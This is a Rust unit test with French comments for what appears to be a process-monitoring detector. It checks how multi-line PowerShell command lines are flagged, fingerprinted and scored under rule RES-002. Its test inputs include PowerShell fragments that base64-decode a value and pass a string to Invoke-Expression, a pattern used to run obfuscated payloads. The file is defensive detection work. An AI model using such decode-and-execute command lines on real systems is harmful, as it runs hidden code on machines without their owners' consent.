/// Relecture, 1.2 : effets du franchissement. L'empreinte d'une ligne sur plusieurs lignes gagne les motifs vus au-delà du
/// saut de ligne (une exception posée avant ne s'applique plus, sens prudent) ; celle d'une ligne seule ne change pas ;
/// une connexion de ce PowerShell gagne l'indice « ligne-commande » de RES-002 (3 points, le seuil de la règle)
#[test]
fn prc_002_plusieurs_lignes_empreinte_et_indice_res_002() {
    use crate::moniteur::{codes_flux, regle_flux, score_flux, IndicesFlux};
    let alerte = |l: &str| crate::processus::alerte_processus(1, &crate::processus::InfoProcessus::pour_test(POWERSHELL, Some(l), Some(EXPLORATEUR))).expect("PRC-002");
    let avant = "powershell -c [Convert]::FromBase64String($x)";
    let apres = alerte(&format!("{avant}\r\nInvoke-Expression $s"));
    assert_eq!((alerte(avant).comportement.as_str(), apres.comportement.as_str()), ("PRC-002:obscurci", "PRC-002:obscurci,telecharge"));
    let empreinte = |a: &crate::commun::Alerte| crate::apprentissage::signature_avec(a, "éditeur");
    assert_ne!(empreinte(&alerte(avant)), empreinte(&apres));
    for (ligne, attendu) in [("powershell -c \"$a=1\r\nInvoke-Expression $s\"", true), ("powershell -c \"$a=1\r\nGet-Date\"", false),
                             ("bash -c \"echo powershell\r\necho Invoke-Expression\"", false)] {
        let i = IndicesFlux { suspicion_ligne: crate::processus::suspicion(ligne), ..indices_banals() };
        let score = score_flux(&i).0;
        assert_eq!((codes_flux(&i).contains("ligne-commande"), score), (attendu, if attendu { 3 } else { 0 }), "{ligne:?}");
        assert_eq!(regle_flux(false, true, false, score) == Some("RES-002"), attendu, "{ligne:?}");
    }
}
